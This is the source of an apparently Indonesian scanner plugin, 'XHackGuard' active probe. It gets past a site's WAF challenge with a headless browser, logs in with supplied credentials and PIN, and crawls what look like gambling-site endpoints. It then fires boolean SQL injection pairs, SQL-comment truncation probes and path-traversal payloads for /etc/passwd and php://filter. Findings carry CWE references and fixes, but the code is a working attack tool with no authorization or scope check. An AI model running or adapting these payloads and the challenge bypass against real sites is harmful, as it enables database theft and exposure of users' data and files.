"""
XHackGuard - active probe (URL-driven)
======================================

Tempel URL di kolom Target, centang plugin, Run. Kredensial ikut di query:

    https://target.tld/?__u=user&__p=pass&__pin=1234

Bila Playwright terpasang, challenge WAF diselesaikan browser sungguhan lalu
cookienya disalin. Bila tidak, klien bawaan dipakai dan cookie boleh diimpor
dari berkas. Setelah sesi sah: parameter dipetakan, charset disimpulkan, lalu
boolean SQLi, IDOR berbasis komentar, dan LFI diuji.
"""
from __future__ import annotations

import json
import re
import urllib.parse
from pathlib import Path

from core.plugin_api import Finding, Plugin, ScanContext, Severity

from .http_client import Session

SENTINEL = "q1018"
PROBE_CHARS = ["'", '"', "=", ">", "<", ",", "*", "(", ")", " ", "-", "/", ".", "%", "#"]
SQL_BOOL = [
    ("{s}' AND '1'='1", "{s}' AND '1'='2"),
    ("{s}' AND 1=1-- ", "{s}' AND 1=2-- "),
    ("{s} AND 1=1", "{s} AND 1=2"),
    ("{s} AND 1=1-- ", "{s} AND 1=2-- "),
]
IDOR = ["{s}-- ", "{s}'-- ", "{s}%23"]
LFI = [
    "../../../../../../etc/passwd",
    "....//....//....//etc/passwd",
    "php://filter/convert.base64-encode/resource=index",
]
STATIC = {
    "lobby", "history", "number", "deposit", "support", "referral", "promotion",
    "slot", "lottery", "casino", "poker", "bola", "esports", "arcade", "download",
    "vip", "register", "rules", "news", "data", "param", "json", "post",
    "ceklogin", "verifpin", "assets", "mobile", "game", "minigame",
}
LINK_RX = re.compile(r'(?:href|src|action)="([^"#]+)"', re.I)
JSON_RX = re.compile(r"(/json/[A-Za-z0-9_/\-]+)")
UA_DEFAULT = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")


def _enc(v: str) -> str:
    return urllib.parse.quote(v, safe="")


class ActiveProbe(Plugin):
    id = "active.probe"
    name = "Active probe: URL masuk, SQLi / IDOR / LFI otomatis"
    description = ("Tempel URL di kolom Target. Plugin membuka sesi (browser bila "
                   "Playwright ada), login dengan kredensial dari query, memetakan "
                   "parameter, menyimpulkan charset, lalu mengonfirmasi boolean "
                   "SQLi, IDOR berbasis komentar, dan path traversal.")
    version = "0.3.0"
    category = "recon"
    order = 500
    accepts = ("directory", "url")
    enabled_by_default = True

    def run(self, ctx: ScanContext):
        target = self._parse(ctx)
        if not target:
            ctx.log(f"{self.id}: target bukan URL, dilewati")
            return ctx.summary()
        base, user, pwd, pin = target
        ctx.log(f"{self.id}: target {base}")

        ses, closer = self._session(ctx, base)
        try:
            status, body = ses.fetch("/")
            if status == 403:
                self._waf(ctx, body)
                return ctx.summary()
            if user and pwd:
                if not self._login(ctx, ses, user, pwd, pin):
                    ctx.log(f"{self.id}: login gagal, lanjut sebagai tamu")

            targets = self._crawl(ctx, ses, ["/", "/lobby", "/history/number",
                                             "/referral/v2", "/promotion/wl"])
            ctx.log(f"{self.id}: {len(targets)} parameter")
            for tpl, orig in targets:
                ctx.check_cancel()
                self._probe(ctx, ses, tpl, orig)
        finally:
            closer()

        return ctx.summary()

    # -- target ----------------------------------------------------------- #
    @staticmethod
    def _parse(ctx) -> tuple[str, str, str, str] | None:
        raw = (ctx.target or "").strip()
        cfg = {}
        cfg_path = Path(ctx.root or ".") / "xhackguard-active.json"
        if cfg_path.exists():
            try:
                cfg = json.loads(cfg_path.read_text(encoding="utf-8"))
            except ValueError:
                cfg = {}
        if not raw.startswith("http"):
            raw = str(cfg.get("base_url", ""))
        if not raw.startswith("http"):
            return None
        parts = urllib.parse.urlsplit(raw)
        q = dict(urllib.parse.parse_qsl(parts.query))
        base = urllib.parse.urlunsplit((parts.scheme, parts.netloc, "", "", ""))
        return (base, q.pop("__u", "") or cfg.get("user", ""),
                q.pop("__p", "") or cfg.get("pass", ""),
                q.pop("__pin", "") or cfg.get("pin", ""))

    # -- sesi ------------------------------------------------------------- #
    def _session(self, ctx, base: str):
        try:
            from playwright.sync_api import sync_playwright
        except ImportError:
            ctx.log(f"{self.id}: Playwright tidak ada, pakai klien bawaan")
            ses = Session(base, UA_DEFAULT, delay=0.3)
            jar = Path(ctx.root or ".") / "cookies.txt"
            if jar.exists():
                ses.inject(self._netscape(jar))
            return ses, lambda: None

        pw = sync_playwright().start()
        br = pw.chromium.launch(headless=True)
        bctx = br.new_context(viewport={"width": 1366, "height": 900})
        page = bctx.new_page()
        page.goto(base + "/", wait_until="domcontentloaded", timeout=60000)
        for _ in range(40):
            if "just a moment" not in page.title().lower():
                break
            page.wait_for_timeout(1000)
        ua = page.evaluate("navigator.userAgent")
        cookies = {c["name"]: c["value"] for c in bctx.cookies()}
        ctx.log(f"{self.id}: browser siap, {len(cookies)} cookie")

        ses = Session(base, ua, delay=0.25)
        ses.inject(cookies)

        def closer():
            try:
                br.close()
                pw.stop()
            except Exception:
                pass

        return ses, closer

    @staticmethod
    def _netscape(path: Path) -> dict:
        out = {}
        for line in path.read_text(encoding="utf-8", errors="replace").splitlines():
            if not line or line.startswith("#") and "HttpOnly" not in line:
                continue
            f = line.lstrip("#").split("\t")
            if len(f) >= 7:
                out[f[5]] = f[6]
        return out

    # -- auth ------------------------------------------------------------- #
    def _login(self, ctx, ses: Session, user: str, pwd: str, pin: str) -> bool:
        _, home = ses.fetch("/")
        m = re.search(rb'name="csrf-token" content="([^"]+)"', home)
        if m:
            ses.token = m.group(1).decode()
        body = json.dumps({"entered_login": user,
                           "entered_password": pwd}).encode()
        status, resp = ses.fetch("/json/post/ceklogin", "POST", body,
                                 {"Content-Type": "application/json",
                                  "Accept": "application/json"})
        ctx.log(f"{self.id}: login {status} {resp[:80].decode(errors='replace')}")
        if b"redirect_index" not in resp:
            return False
        _, home = ses.fetch("/")
        m2 = re.search(rb'name="csrf-token" content="([^"]+)"', home)
        if m2:
            ses.token = m2.group(1).decode()
        if pin:
            status, resp = ses.fetch("/json/post/verifpin", "POST",
                                     json.dumps({"rekening_4digit": pin}).encode(),
                                     {"Content-Type": "application/json"})
            ctx.log(f"{self.id}: verifpin {status}")
        return True

    def _waf(self, ctx, body: bytes) -> None:
        ctx.report(Finding(
            title="Instance menantang klien, sesi belum sah",
            severity=Severity.INFO, category="recon", file=ctx.target,
            evidence=body[:180].decode("utf-8", "replace"),
            description="Challenge WAF tidak terlewati.",
            impact="Hasil probe bisa kosong tanpa benar-benar bersih.",
            remediation="Pasang Playwright (pip install playwright) atau taruh cookies.txt hasil browser di folder target.",
            plugin_id=self.id, tags=["waf"]))
        ctx.log(f"{self.id}: diblokir WAF")

    # -- inventaris ------------------------------------------------------- #
    def _crawl(self, ctx, ses: Session, seeds) -> list[tuple[str, str]]:
        seen, queue, targets = set(), list(seeds), []
        while queue and len(seen) < 60:
            ctx.check_cancel()
            path = queue.pop(0)
            if path in seen:
                continue
            seen.add(path)
            status, body = ses.fetch(path)
            if status != 200:
                continue
            text = body.decode("utf-8", "replace")
            for hit in LINK_RX.findall(text) + JSON_RX.findall(text):
                if hit.startswith("http"):
                    hit = urllib.parse.urlsplit(hit).path or "/"
                if hit.endswith((".css", ".png", ".jpg", ".webp", ".svg", ".ico", ".gif", ".js")):
                    continue
                if hit not in seen and len(queue) < 45:
                    queue.append(hit)
        for p in seen:
            targets.extend(self._templates(p))
        return targets[:80]

    @staticmethod
    def _templates(url: str) -> list[tuple[str, str]]:
        parts = urllib.parse.urlsplit(url)
        out = []
        if parts.query:
            pairs = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)
            for i, (k, _v) in enumerate(pairs):
                marked = list(pairs)
                marked[i] = (k, SENTINEL)
                out.append((urllib.parse.urlunsplit(
                    parts._replace(query=urllib.parse.urlencode(marked))), url))
            return out
        segs = parts.path.split("/")
        for i, seg in enumerate(segs):
            if len(seg) < 2 or not re.fullmatch(r"[A-Za-z0-9_\-]+", seg):
                continue
            if seg.lower() in STATIC:
                continue
            marked = list(segs)
            marked[i] = SENTINEL
            out.append((urllib.parse.urlunsplit(
                parts._replace(path="/".join(marked))), url))
        return out

    # -- probe ------------------------------------------------------------ #
    def _send(self, ses: Session, tpl: str, payload: str):
        return ses.fetch(tpl.replace(SENTINEL, _enc(payload), 1))

    def _probe(self, ctx, ses: Session, tpl: str, orig: str) -> None:
        base_status, base_body = ses.fetch(orig)
        if base_status == 0 or base_status >= 400:
            return
        base_len = len(base_body)

        allowed = set()
        for ch in PROBE_CHARS:
            st, b = self._send(ses, tpl, SENTINEL + ch)
            if st == base_status and abs(len(b) - base_len) <= 8:
                allowed.add(ch)
        if not allowed:
            return
        ctx.log(f"{self.id}: {tpl} charset={''.join(sorted(allowed))}")

        if "=" in allowed and "'" in allowed:
            for t_t, t_f in SQL_BOOL:
                st_t, b_t = self._send(ses, tpl, t_t.format(s=SENTINEL))
                st_f, b_f = self._send(ses, tpl, t_f.format(s=SENTINEL))
                if st_t == 200 and st_f == 200 and abs(len(b_t) - len(b_f)) > 20:
                    self._sql(ctx, tpl, t_t, t_f, len(b_t), len(b_f))
                    break

        if "-" in allowed:
            for t in IDOR:
                if "'" in t and "'" not in allowed:
                    continue
                st, b = self._send(ses, tpl, t.format(s=SENTINEL))
                if st == 200 and abs(len(b) - base_len) > 50:
                    self._idor(ctx, tpl, t, base_len, len(b))
                    break

        if "/" in allowed:
            for t in LFI:
                st, b = self._send(ses, tpl, t)
                if st == 200 and (b"root:x:0:0" in b or b"bin/bash" in b):
                    self._lfi(ctx, tpl, t, b)
                    break

    # -- temuan ----------------------------------------------------------- #
    def _sql(self, ctx, path, t_t, t_f, lt, lf):
        ctx.report(Finding(
            title="SQL injection boolean pada parameter URL",
            severity=Severity.HIGH, category="injection", file=path,
            evidence=f"{t_t} -> {lt} byte\n{t_f} -> {lf} byte",
            description=("Payload benar dan salah menghasilkan panjang berbeda, "
                         "jadi parameter masuk ke query tanpa binding."),
            impact="Seluruh basis data terbaca, termasuk kredensial pengguna.",
            remediation="Pakai prepared statement berparameter.",
            cwe="CWE-89", owasp="A03:2021", plugin_id=self.id,
            tags=["sqli", "active"]))
        ctx.log(f"{self.id}: SQLi {path}")

    def _idor(self, ctx, path, tpl, bl, pl):
        ctx.report(Finding(
            title="Klausa query terpotong komentar (indikasi IDOR)",
            severity=Severity.MEDIUM, category="access-control", file=path,
            evidence=f"{tpl}\nbaseline {bl} byte -> payload {pl} byte",
            description="Komentar SQL memotong sisa klausa, termasuk filter pemilik.",
            impact="Data pengguna lain terbaca dengan menebak identifier.",
            remediation="Ikat ulang scope pemilik setelah parameter.",
            cwe="CWE-639", owasp="A01:2021", plugin_id=self.id,
            tags=["idor", "active"]))
        ctx.log(f"{self.id}: IDOR {path}")

    def _lfi(self, ctx, path, tpl, body):
        ctx.report(Finding(
            title="Path traversal membaca berkas di luar docroot",
            severity=Severity.HIGH, category="injection", file=path,
            evidence=f"{tpl}\n{body[:160].decode(errors='replace')}",
            description="Parameter menerima path relatif dan menampilkan isi berkas sistem.",
            impact="Kredensial konfigurasi dan kode sumber terbaca.",
            remediation="Normalisasi path dan batasi ke direktori yang diizinkan.",
            cwe="CWE-22", owasp="A01:2021", plugin_id=self.id,
            tags=["lfi", "active"]))
        ctx.log(f"{self.id}: LFI {path}")
